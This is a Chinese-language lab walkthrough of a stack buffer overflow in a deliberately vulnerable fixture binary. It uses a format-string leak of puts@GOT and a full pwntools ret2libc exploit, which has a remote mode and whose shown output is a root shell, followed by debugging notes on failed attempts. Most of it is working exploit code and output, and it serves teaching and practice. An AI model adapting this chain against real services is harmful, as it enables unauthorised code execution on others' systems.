# pwn-stack-rop-ret2libc · 端到端演练（fixture `vuln`，真数字）

夹具：`/mnt/g/Handler/temp/_pwn-spec/fixtures/vuln`（非 PIE、无 canary、full RELRO、NX）。
运行时 glibc：`/usr/lib/x86_64-linux-gnu/libc.so.6`，GLIBC **2.43-8**，sha256 `2c8b2f03…f2757d9`。

---

## 1. 题面与产物

### 1.1 反推题面

菜单笔记程序，六个功能 `1 add / 2 show / 3 edit / 4 del / 5 stack / 6 fmt`。两条有用：

- **5 = `read(0, rbp-0x50, 0x200)` 后 `printf("bye %s\n", buf)`** —— 512 字节进 80 字节栈帧，且回显。
- **6 = `read(0, rbp-0x50, 0x100)` 后 `printf(buf)`** —— 格式化字符串。

### 1.2 `handoff.json` 片段

```json
{
  "file": "./vuln", "size": 16104,
  "sha256": "87b1171de02d8211b1cfc37d1d8755b250377e95bf746254239823e1e07bd55e",
  "arch": "x86-64", "bits": 64, "endian": "little", "type": "EXEC", "pie": false,
  "entry": "0x4010b0", "interp": "/lib64/ld-linux-x86-64.so.2", "needed": ["libc.so.6"],
  "protections": {"nx": true, "pie": false, "canary": false, "relro": "full",
                  "fortify": false, "got_writable": false, "got_addr": "0x403f98"},
  "imports": {"dynsym_count": 12,
              "dangers": [{"symbol": "read", "category": "stack", "und": true,
                           "plt_index": 3, "plt": "0x401060", "got": "0x403fc8"},
                          {"symbol": "printf", "category": "fmt", "und": true,
                           "plt_index": 2, "plt": "0x401050", "got": "0x403fc0"}],
              "plt": {"plt_base": "0x401020", "stride": "0x10", "count": 8}},
  "seccomp": {"verdict": "absent", "hits": [], "advice": "静态未见；仍建议 dump"},
  "next_actions": ["Full RELRO：改 GOT 路线关死，走栈上 ROP"]
}
```

### 1.3 `checksec`

```
$ checksec --file=vuln
    Arch:       amd64-64-little
    RELRO:      Full RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
    Stripped:   No
```

`No canary` + `No PIE` + `NX` ⇒ 直接覆盖返回地址、地址写死、只能 ROP。full RELRO ⇒ 别想改 GOT。

---

## 2. 静态定位

```
$ objdump -d -M intel --start-address=0x4014a9 --stop-address=0x401538 vuln
  4014a9:	lea    rax,[rip+0xbad]        # 40205d <_IO_stdin_used+0x5d>   ← "say:"
  4014b3:	call   401040 <puts@plt>
  4014b8:	lea    rax,[rbp-0x50]                                        ← buf
  4014bc:	mov    edx,0x200                                            ← 长度 512
  4014c1:	mov    rsi,rax
  4014c4:	mov    edi,0x0
  4014c9:	call   401060 <read@plt>                                      ← 溢出点
  4014ce:	lea    rax,[rbp-0x50]
  4014d2:	lea    rdx,[rip+0xb89]        # 402062 <_IO_stdin_used+0x62>   ← "bye %s\n"
  4014e4:	call   401050 <printf@plt>
  401521:	jmp    40152a <main+0x37e>
  401523:	mov    eax,0x0                                               ← 无效菜单项落这里
  40152a:	jmp    4011d3 <main+0x27>                                    ← 回菜单
  40152f:	mov    rbx,QWORD PTR [rbp-0x8]                               ← 退出路径：先解引用 rbp
  401533:	leave
  401534:	ret
```

option 6（格式化字符串）在 `0x4014eb` 起：`puts("fmt:")` → `read(0, rbp-0x50, 0x100)` @`0x40150b` → `printf(buf)` @`0x40151c`。

四个关键地址：`buf = rbp-0x50`、`read` 调用 `0x4014c9`、`leave; ret` = `0x401533`/`0x401534`、退出路径的 `mov rbx,[rbp-0x8]` = `0x40152f`。

---

## 3. 动态实测

### 3.1 偏移：pattern 灌进去，崩在 `ret` 上

```
$ python3 helper.py cyclic --len 200 --raw --out /tmp/pat.bin
$ ( printf '5\n'; sleep 0.4; cat /tmp/pat.bin; sleep 0.6 ) | gdb -q -nx -batch \
    -ex 'run < /tmp/in_pwn' -ex 'info registers rip rbp rsp' -ex 'x/4i $pc' -ex 'x/8gx $rsp' ./vuln
Program received signal SIGSEGV, Segmentation fault.
0x0000000000401534 in main ()
rip            0x401534            0x401534 <main+904>
rbp            0x6161617661616175  0x6161617661616175
rsp            0x7fffffffdf38      0x7fffffffdf38
=> 0x401534 <main+904>:	ret
   0x401535:	add    %al,(%rax)
0x7fffffffdf38:	0x6161617861616177	0x6261617a61616179
0x7fffffffdf48:	0x6261616362616162	0x6261616562616164
$1 = 0x6161617861616177
```

- `$pc` **没变**（还停在 `0x401534` 的 `ret`）⇒ 覆盖到的是 **saved rbp**，`leave` 把它灌进 `rsp`，`ret` 从非法地址取目标 → #GP。
- `rbp = 0x6161617661616175` = pattern[80:88] = `uaaavaaa` ⇒ **offset_rbp = 80**。
- `[rsp] = 0x6161617861616177` = pattern[88:96] = `waaaxaaa` ⇒ **offset_ret = 88**。

```
$ python3 helper.py offset --value 0x6161617861616177 --width 8
value  : 77 61 61 61 78 61 61 61
offset : 88   (width=8, little, source=de Bruijn B(26,4))
window : 77 61 61 61 → 88（8 字节不命中时的兜底口径）
```

> 源码里 `char[64]`，按"64+8"算会得到 72——**实测是 88**。差值来自 `push rbx` 与 `sub rsp,0x58` 的填充。
> 另：pwntools `cyclic_find(0x6161617861616177)` 会先警告 `expected an integer argument <= 0xffffffff` 再截到低 4 字节，结果也是 88，但口径是 4 字节——真要 8 字节口径必须 `n=8`。

### 3.2 泄漏面：fmt 槽位与 GOT 落点

option 6 的 `printf(buf)` 里，槽位是**实测**的，不是推测：

```
$ probe: send b"%1$p|%19$p"
%1$p = 0x7ffd…  （= buf 自身地址，后面还原 saved rbp 要用）
%19$p = libc 返回地址，delta 在两次测量里出现过 0x29f75 与 0x29fba

$ probe: send b"%9$sAAAA" + p64(0x403fb8)
raw  = 0a 60 7d a9 2c c7 7d 41 41 41 41
                                 → 去掉 puts("fmt:") 自带的 \n，6 字节 puts = 0x…7d60
mem@0x403fb8 = 60 7d a9 2c c7 7d 00 00 → 0x7dc72ca97d60
libc base（/proc/<pid>/maps）= 0x7dc72ca16000
0x7dc72ca97d60 - 0x7dc72ca16000 = 0x81d60  ← 与 readelf 的 puts@0x81d60 一致
```

槽位结论：`%8` = `buf[0:8]`、`%9` = `buf[8:16]`。所以"读任意地址"的写法是
`b"%9$sAAAA" + p64(TARGET)`——格式串必须占满 `buf[0:8]`，目标地址放 `buf[8:16]`。

`%19$p` 的 delta 会漂（两次实测 `0x29f75` / `0x29fba`，差 0x45），所以**别拿它当主锚点**；能页对齐自检的 GOT 落点才稳。

### 3.3 libc 身份：夹具 2.42 与运行时 2.43 不同源

```
$ sha256sum ./libc.so.6 /usr/lib/x86_64-linux-gnu/libc.so.6
60e497ccae98697a7aa6299c2c1cc4c248a6fb901341d1a2ac0da6f7485e2f27  ./libc.so.6            (2.42-13, puts@0x82060)
2c8b2f031b1fc37db0f77c1696e214d49e6e9f4ffbe8e909b17bf44f5f2757d9  /usr/lib/…/libc.so.6    (2.43-8,  puts@0x81d60)
$ strings -a /usr/lib/x86_64-linux-gnu/libc.so.6 | grep -m1 'GNU C Library'
GNU C Library (Debian GLIBC 2.43-8) stable release version 2.43.
```

本演练用**运行时那一份**算偏移：`puts 0x81d60 / system 0x541b0 / "/bin/sh" 0x1ab1b2 / pop rdi;ret 0x2aaf7 / ret 0x28676`。
用夹具 2.42 的 `0x82060` 算出来的链会偏 0x300，症状见 §6.4。

---

## 4. 完整 exp（真跑 3/3 通过）

```python
#!/usr/bin/env python3
"""vuln 两阶段 ret2libc（walkthrough 用）。

  LOCAL : python3 exp.py            → 打本地 ./vuln
  GDB   : python3 exp.py gdb        → gdb.debug 在 0x401534 下断
  REMOTE: python3 exp.py remote HOST PORT
  失败对照: python3 exp.py local noalign
"""
import sys
import time

from pwn import *

context.log_level = "info"
context.arch = "amd64"
context.os = "linux"

BIN = "./vuln"
LIBC = "/usr/lib/x86_64-linux-gnu/libc.so.6"   # 运行时那一份（2.43-8）
MENU = b"6) fmt\n"
OFF_RBP = 0x50
OFF_RET = 0x58
PUTS_GOT = 0x403FB8      # readelf -r vuln | grep 403fb8 → R_X86_64_JUMP_SLOT puts
PUTS_OFF = 0x81D60       # readelf -sW libc | grep ' puts@@'  ← 与上面同一份 libc
SYSTEM_OFF = 0x541B0
BINSH_OFF = 0x1AB1B2
POP_RDI = 0x2AAF7
RET = 0x28676

mode = sys.argv[1] if len(sys.argv) > 1 else "local"
noalign = "noalign" in sys.argv[2:]


def start():
    if mode == "remote":
        return remote(sys.argv[2], int(sys.argv[3]))
    if mode == "gdb":
        return gdb.debug([BIN], gdbscript="b *0x401534\ncontinue\n")
    return process(BIN)


io = start()

# ── 阶段 1：两次 option 6 泄漏。buf 地址用来还原 saved rbp；puts@got 用来算 libc base。
io.sendlineafter(MENU, b"6")
io.recvuntil(b"fmt:")
io.send(b"%1$p")
buf_addr = int(io.recvuntil(b"1) add", drop=True).split(b"\n")[-1], 16)

io.sendlineafter(MENU, b"6")
io.recvuntil(b"fmt:")
io.send(b"%9$sAAAA" + p64(PUTS_GOT))          # 槽 9 = buf[8:16] = 目标地址
raw = io.recvuntil(b"AAAA", drop=True).lstrip(b"\n")
puts_leak = u64(raw[:6].ljust(8, b"\x00"))
base = puts_leak - PUTS_OFF
assert base & 0xFFF == 0, "base 没页对齐，说明 libc 与运行时不是同一份"
log.success("buf=%#x puts=%#x libc_base=%#x", buf_addr, puts_leak, base)

# ── 阶段 2：option 5 的 read(0, rbp-0x50, 0x200) 覆盖返回地址。
pop_rdi = base + POP_RDI
ret = base + RET
binsh = base + BINSH_OFF
system = base + SYSTEM_OFF

chain = [pop_rdi, binsh, system]
if not noalign:
    chain = [ret] + chain        # 对齐：system 内部 movaps 需要 rsp 16 字节对齐
payload = (b"A" * OFF_RBP                # 0x00-0x4f 填充
           + p64(buf_addr + OFF_RBP)     # 0x50 saved rbp：不还原就会在 mov rbx,[rbp-8] 崩
           + b"".join(p64(x) for x in chain))
log.info("payload=%d bytes align=%s", len(payload), not noalign)

io.sendlineafter(MENU, b"5")
io.recvuntil(b"say:")
io.send(payload)
time.sleep(0.3)
io.sendline(b"7")                # 无效菜单项 → 直接走 leave; ret，不吞掉后面的 shell 命令
time.sleep(0.2)
io.sendline(b"echo PWNED_$((40+2)); id")
io.interactive() if mode == "gdb" else print(io.recvrepeat(1.0).decode("latin1")[-300:])
io.close()
```

真跑输出（第 2、3 次同样结果）：

```
$ cd /mnt/g/Handler/temp/_pwn-spec/fixtures && ln -sf vuln /tmp/vuln && cd /tmp && python3 exp.py
[x] Starting local process './vuln'
[+] Starting local process './vuln': pid 352
[+] buf=0x7fff1bf5c030 puts=0x730faf459d60 libc_base=0x730faf3d8000
[*] payload=120 bytes align=True

bye AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAÀõÿ
1) add 2) show 3) edit 4) del 5) stack 6) fmt
PWNED_42
uid=0(root) gid=0(root) groups=0(root)

[*] Stopped process './vuln' (pid 352)
```

- `label=120 bytes` = `0x50` 填充 + 8 字节 saved rbp + 4×8 字节链（`ret, pop_rdi, binsh, system`）。
- `libc_base` 页对齐自检通过 ⇒ 手上 libc 与进程里那份同源。
- `PWNED_42` 是 `echo PWNED_$((40+2))` 的展开，`uid=0(root)` 来自 `id` —— 证明是**真的 shell**，不是回显。

---

## 5. 画布记录

```python
canvas_upsert_node(node_id="cap_stack_ovf_88", title="能力：栈溢出 → 可控 RIP @offset 88",
    kind="capability",
    summary="option5 read(0, rbp-0x50, 0x200)：512 字节进 80 字节栈帧；buf=rbp-0x50，saved rbp=+80，return addr=+88；非 PIE、无 canary、full RELRO。",
    parent_ids=["sink_read_4014c9"], edge_label="leaks",
    original_name="main", semantic_name="menu_stack_option5", address="0x4014c9",
    extracted_data=[{"label": "offset_ret", "value": "88", "note": "cyclic -l 0x6161617861616177"},
                    {"label": "offset_rbp", "value": "80", "note": "rbp=0x6161617661616175"},
                    {"label": "buf", "value": "rbp-0x50"},
                    {"label": "len_src", "value": "0x200 常量 @0x4014bc"},
                    {"label": "prot", "value": "NX=on PIE=off Canary=off RELRO=full"}],
    evidence_path="artifacts/handoff.json")

canvas_upsert_node(node_id="cap_libc_leak_puts_got", title="能力：puts@got 泄漏 → libc base",
    kind="capability",
    summary="option6 printf(buf)：%9$s 解 buf[8:16]=p64(0x403fb8) 读 6 字节；实测 0x730faf459d60 - 0x81d60 = 0x730faf3d8000（页对齐）。",
    parent_ids=["main_4011ac"], edge_label="leaks",
    address="0x40151c",
    extracted_data=[{"label": "slot", "value": "%9$s", "note": "%8=buf[0:8], %9=buf[8:16]"},
                    {"label": "got", "value": "0x403fb8"},
                    {"label": "leak", "value": "0x730faf459d60"},
                    {"label": "base", "value": "0x730faf3d8000"}])

canvas_upsert_node(node_id="act_ret2libc_chain", title="动作：ret2libc（链首 ret + saved rbp 还原）",
    kind="action",
    summary="payload = A*0x50 + p64(buf+0x50) + [ret, pop_rdi, binsh, system]（120 字节）；回显 PWNED_42 / uid=0(root)。",
    parent_ids=["cap_stack_ovf_88", "cap_libc_leak_puts_got"], edge_label="escalates",
    extracted_data=[{"label": "align", "value": "ret 0x28676", "note": "去掉就崩 do_system+101 movaps"},
                    {"label": "gadgets", "value": "pop rdi 0x2aaf7 / system 0x541b0 / binsh 0x1ab1b2"},
                    {"label": "trigger", "value": "菜单送 7", "note": "避免 scanf 吞掉 shell 命令"}])

canvas_upsert_node(node_id="find_movaps_misalign", title="发现：未对齐崩在 do_system+101",
    kind="finding",
    summary="movaps %xmm1,(%rsp) @do_system+101，rsp=0x7ffe987a7ec8（低半字节 8）；bt #0 do_system(line='/bin/sh') 说明链已到 system，只差 8 字节。",
    parent_ids=["act_ret2libc_chain"], edge_label="verifies",
    address="0x7c12b80cdd65",
    extracted_data=[{"label": "insn", "value": "movaps %xmm1,(%rsp)"},
                    {"label": "rsp_mod16", "value": "8"},
                    {"label": "fix", "value": "链首加 ret"}])

canvas_group_nodes(group_id="grp_chain_vuln_ret2libc", title="利用链：vuln → ret2libc",
    summary="栈溢出(88) → puts@got 泄漏 → 对齐补 ret → system('/bin/sh')；3/3 稳定。",
    member_ids=["cap_stack_ovf_88", "cap_libc_leak_puts_got", "act_ret2libc_chain", "find_movaps_misalign"],
    parent_ids=["bin_vuln_401000"], collapsed_default=True)
```

---

## 6. 失败路径（全部真踩）

### 6.1 不写回 saved rbp：先崩在 `mov rbx,[rbp-0x8]`，根本到不了 `ret`

第一版 payload 是 `b"A"*88 + chain`，结果：程序把 `bye AAAA…` 正常回显、菜单回到屏幕、然后死，没有 shell。

根因在静态片段里就能看到：退出路径第一句是 `0x40152f: mov rbx,QWORD PTR [rbp-0x8]`，`rbp` 被踩成 `0x4141414141414141` 时这句就是一次非法解引用。
**修法**：`%1$p` 拿 `buf`（实测就是 `buf` 自身），把 `buf+0x50` 写回 `+0x50` 那一格。

### 6.2 `scanf` 吞掉 shell 命令：shell 起来了但没有输出

第二版把 payload 发完就直接发 `echo …; id`，其中 "echo…" 被菜单的 `__isoc23_scanf("%d")` 读进 stdio 缓冲（`scanf` 失败会把这些字节留在缓冲里），于是 `/bin/sh` 的 `read(0,…)` 什么也拿不到，看起来像"没打通"。

**修法**：用**无效菜单项 `7`** 触发 `main` 返回（走 `0x401523 → 0x40152f` 的退出路径），等链跑起来再发命令。

### 6.3 不补 `ret`：`movaps` 在 `system` 内部炸

```
Program received signal SIGSEGV, Segmentation fault.
0x00007c12b80cdd65 in do_system (line=0x7c12b82251b2 "/bin/sh") at ../sysdeps/posix/system.c:117
--- 崩点 ---
=> 0x7c12b80cdd65 <do_system+101>:	movaps %xmm1,(%rsp)
   0x7c12b80cdd69 <do_system+105>:	lock cmpxchg %edx,0x1957af(%rip)
rip            0x7c12b80cdd65      0x7c12b80cdd65 <do_system+101>
rsp            0x7ffe987a7ec8      0x7ffe987a7ec8
#0  0x00007c12b80cdd65 in do_system (line=0x7c12b82251b2 "/bin/sh") at ../sysdeps/posix/system.c:117
```

两个信息：`bt` 第一帧的 `line=` 就是我们的 `/bin/sh`（**链确实到了 `system`，`rdi` 也对**），
崩在 `movaps` 且 `rsp` 低半字节是 `8` ⇒ 只是 16 字节对齐。链首补一个 `ret` gadget 后立刻通。

用 `helper.py align-check` 算同一件事：

```
$ python3 helper.py align-check --rsp 0x7ffe987a7ec8 --pops 3
rsp        : 0x7ffe987a7ec8  (mod16 = 0x8)
qwords     : 3（不含额外 ret）
entry mod16: 0x0   aligned=False
advice     : 不对齐：在链首多塞一个 ret gadget（+8 字节）
```

### 6.4 用夹具 2.42 的 libc 偏移去打 2.43 的进程：崩在 `do_system` 的邻居

`puts_off` 取 `0x82060`（夹具 2.42），而进程里是 2.43 的 `0x81d60` ⇒ `base` 差 `0x300`，链跳进 `system` 附近但不在入口。
症状与选错 gadget 一样，都是 `SIGSEGV`，唯一分辨办法是核对 libc 身份：

```
$ sha256sum ./libc.so.6 /usr/lib/x86_64-linux-gnu/libc.so.6
$ python3 -c "from pwn import *; l=ELF('/usr/lib/x86_64-linux-gnu/libc.so.6'); print(hex(l.symbols['puts']), hex(l.symbols['system']))"
0x81d60 0x541b0
```

---

## 7. 验收

1. **偏移可复现**：`cyclic -l` 得 88（`--width 8` 口径也 88），`rbp` 80；三次崩点同为 `0x401534` 且 `[rsp]=0x6161617861616177`。
2. **链稳定**：`python3 exp.py` 连续 3 次都出 `PWNED_42` + `uid=0(root)`，无一次 EOF。
3. **失败可解释**：`noalign` 分支稳定复现 `do_system+101 movaps` 崩点（§6.3 回显）；saved rbp 不写回时稳定崩在 `mov rbx,[rbp-0x8]`（§6.1）。
